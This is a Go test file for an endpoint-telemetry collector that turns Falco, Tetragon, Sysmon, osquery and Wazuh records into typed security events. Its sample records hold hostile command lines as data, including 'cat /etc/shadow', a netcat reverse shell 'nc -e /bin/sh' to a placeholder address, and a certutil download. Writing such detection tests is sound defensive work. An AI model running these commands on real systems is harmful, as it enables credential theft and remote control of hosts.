package collect

import (
	"fmt"
	"strings"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

func endpointReader(kind string) *endpointCollector {
	return NewEndpointCollector(kind, "x", "").(*endpointCollector)
}

func readOne(t *testing.T, kind, line string) *core.SecurityEvent {
	t.Helper()
	events, ok := endpointReader(kind).read(line)
	if !ok || len(events) != 1 {
		t.Fatalf("%s: %d events, ok=%v", kind, len(events), ok)
	}
	return events[0]
}

func TestEndpointRecordsBecomeTypedReports(t *testing.T) {
	for name, tc := range map[string]struct {
		kind, line, event string
		severity          core.Severity
		want              map[string]string
	}{
		"falco": {"falco", `{"hostname":"n1","output":"x","priority":"Warning","rule":"Read sensitive file untrusted","source":"syscall","tags":["T1555","filesystem"],"time":"2026-12-24T01:00:00Z","output_fields":{"proc.name":"cat","proc.cmdline":"cat /etc/shadow","proc.pname":"bash","proc.pid":42,"user.name":"root","fd.name":"/etc/shadow","container.id":"<NA>"}}`,
			"external_finding", core.SeverityMedium, map[string]string{"rule": "Read sensitive file untrusted", "process_name": "cat", "pid": "42", "path": "/etc/shadow", "container_id": "", "host_id": "n1"}},
		"tetragon exec": {"tetragon", `{"process_exec":{"process":{"pid":7,"uid":0,"binary":"/usr/bin/curl","arguments":"http://example.test"},"parent":{"binary":"/bin/sh"}},"node_name":"k1","time":"2026-12-24T01:00:00Z"}`,
			"process_exec", core.SeverityInfo, map[string]string{"process_name": "curl", "parent_process": "sh", "user_uid": "0", "command_line": "/usr/bin/curl http://example.test"}},
		"tetragon socket": {"tetragon", `{"process_kprobe":{"process":{"pid":7,"binary":"/usr/bin/curl"},"function_name":"tcp_connect","args":[{"sock_arg":{"family":"AF_INET","protocol":"IPPROTO_TCP","saddr":"192.0.2.1","daddr":"198.51.100.2","sport":4000,"dport":443}}]},"node_name":"k1"}`,
			"network_connection", core.SeverityInfo, map[string]string{"dest_port": "443", "protocol": "tcp"}},
		"tetragon policy kill": {"tetragon", `{"process_kprobe":{"process":{"pid":7,"binary":"/bin/vi"},"policy_name":"protect-etc","function_name":"security_file_permission","action":"KPROBE_ACTION_SIGKILL","args":[{"file_arg":{"path":"/etc/passwd"}}]}}`,
			"external_finding", core.SeverityHigh, map[string]string{"rule": "protect-etc", "path": "/etc/passwd"}},
		"sysmon winlogbeat": {"sysmon", `{"winlog":{"provider_name":"Microsoft-Windows-Sysmon","event_id":"1","computer_name":"PC1","event_data":{"Image":"C:\\Windows\\System32\\certutil.exe","CommandLine":"certutil -urlcache -f http://x a","ParentImage":"C:\\Windows\\System32\\cmd.exe","ProcessId":"900","Hashes":"MD5=AA,SHA256=BBCC"}}}`,
			"process_start", core.SeverityInfo, map[string]string{"process_name": "certutil.exe", "parent_process": "cmd.exe", "hash": "bbcc", "host_id": "PC1"}},
		"sysmon nxlog driver": {"sysmon", `{"SourceName":"Microsoft-Windows-Sysmon","EventID":6,"Hostname":"PC1","ImageLoaded":"C:\\Windows\\Temp\\RTCore64.sys","Hashes":"SHA256=DD","Signed":"true"}`,
			"driver_load", core.SeverityInfo, map[string]string{"driver_name": "RTCore64.sys", "hash": "dd"}},
		"sysmon failed lookup": {"sysmon", `{"SourceName":"Microsoft-Windows-Sysmon","EventID":22,"Hostname":"PC1","QueryName":"x1.example","QueryStatus":"9003","QueryResults":"-"}`,
			"dns_query", core.SeverityInfo, map[string]string{"domain": "x1.example", "query_status": "9003", "host_id": "PC1"}},
		"sysmon lookup": {"sysmon", `{"winlog":{"provider_name":"Microsoft-Windows-Sysmon","event_id":"22","computer_name":"PC1","event_data":{"QueryName":"a.example","QueryStatus":"0","QueryResults":"192.0.2.1;"}}}`,
			"dns_query", core.SeverityInfo, map[string]string{"domain": "a.example", "query_status": "0"}},
		"osquery process": {"osquery", `{"name":"procs","hostIdentifier":"h1","unixTime":1,"action":"added","columns":{"pid":"5","path":"/usr/bin/nc","cmdline":"nc -e /bin/sh 192.0.2.9 4444","uid":"0"}}`,
			"process_start", core.SeverityInfo, map[string]string{"process_name": "nc", "host_id": "h1", "query": "procs"}},
		"osquery batch": {"osquery", `{"name":"s","hostname":"h1","diffResults":{"added":[{"pid":"5","remote_address":"198.51.100.2","remote_port":"443","local_address":"192.0.2.1"}],"removed":""}}`,
			"network_connection", core.SeverityInfo, map[string]string{"dest_port": "443"}},
	} {
		t.Run(name, func(t *testing.T) {
			e := readOne(t, tc.kind, tc.line)
			if e.Type != tc.event || e.Severity != tc.severity || !e.ObservationOnly || e.Source != "collector:"+tc.kind {
				t.Fatalf("got %s %s observation=%v source=%s", e.Type, e.Severity, e.ObservationOnly, e.Source)
			}
			for key, want := range tc.want {
				if got, _ := e.Details[key].(string); got != want {
					t.Errorf("%s = %q, want %q", key, got, want)
				}
			}
		})
	}
	e := readOne(t, "tetragon", `{"process_kprobe":{"process":{"binary":"/a"},"args":[{"sock_arg":{"saddr":"192.0.2.1","daddr":"::ffff:198.51.100.2"}}]}}`)
	if e.SourceIP != "192.0.2.1" || e.DestIP != "198.51.100.2" {
		t.Errorf("addresses %q %q", e.SourceIP, e.DestIP)
	}
}

func TestWazuhAlertKeepsVerdictAndFileChange(t *testing.T) {
	const line = `{"timestamp":"t","rule":{"level":%d,"description":"Integrity checksum changed.","id":"550","mitre":{"id":["T1565.001"]}},"agent":{"id":"001","name":"web1","ip":"192.0.2.5"},"syscheck":{"path":"/etc/passwd","event":"modified","sha256_before":"a","sha256_after":"b"}}`
	c := endpointReader("wazuh")
	for level, want := range map[int]core.Severity{0: core.SeverityInfo, 4: core.SeverityLow, 7: core.SeverityMedium, 12: core.SeverityHigh, 15: core.SeverityCritical} {
		events, ok := c.read(fmt.Sprintf(line, level))
		if !ok || len(events) != 2 || events[0].Severity != want || events[1].Type != "file_modified" || events[1].Details["path"] != "/etc/passwd" {
			t.Fatalf("level %d: ok=%v %+v", level, ok, events)
		}
		if events[0].SourceIP != "" {
			t.Fatal("the monitored agent's own address was reported as the source")
		}
	}
	if _, ok := c.read(fmt.Sprintf(line, 99)); ok {
		t.Fatal("impossible level accepted")
	}
}

func TestEndpointReadersCountWhatTheyCannotRead(t *testing.T) {
	rows := strings.TrimSuffix(strings.Repeat(`{"pid":"1","cmdline":"a b"},`, maxOsqueryRows+1), ",")
	if events, ok := endpointReader("osquery").read(`{"name":"q","snapshot":[` + rows + `]}`); ok || len(events) != maxOsqueryRows {
		t.Fatalf("oversized snapshot: %d events, complete=%v", len(events), ok)
	}
	for kind := range endpointParsers {
		for _, line := range []string{"", "null", "[]", `"x"`, `{}`, `{"rule":1,"process_exec":[],"winlog":"x","columns":3}`, strings.Repeat("[", 20000)} {
			if events, ok := endpointReader(kind).read(line); ok || len(events) != 0 {
				t.Errorf("%s accepted %.40q", kind, line)
			}
		}
	}
	// Another provider can reuse the same event numbers.
	if _, ok := endpointReader("sysmon").read(`{"SourceName":"Other","EventID":1,"Image":"a"}`); ok {
		t.Error("record from another Windows provider was read as Sysmon")
	}
	if NewEndpointCollector("unknown", "x", "") != nil {
		t.Error("unknown kind accepted")
	}
}

func FuzzEndpointRecords(f *testing.F) {
	f.Add(`{"process_kprobe":{"args":[null,{"sock_arg":{}}],"policy_name":"p"}}`)
	f.Add(`{"name":"q","diffResults":{"added":[null,1,{"cmdline":" ","pid":1}]}}`)
	f.Fuzz(func(t *testing.T, line string) {
		for kind := range endpointParsers {
			events, _ := endpointReader(kind).read(line)
			for _, e := range events {
				if !e.ObservationOnly || e.Type == "" {
					t.Fatal("untyped or responding event")
				}
			}
		}
	})
}
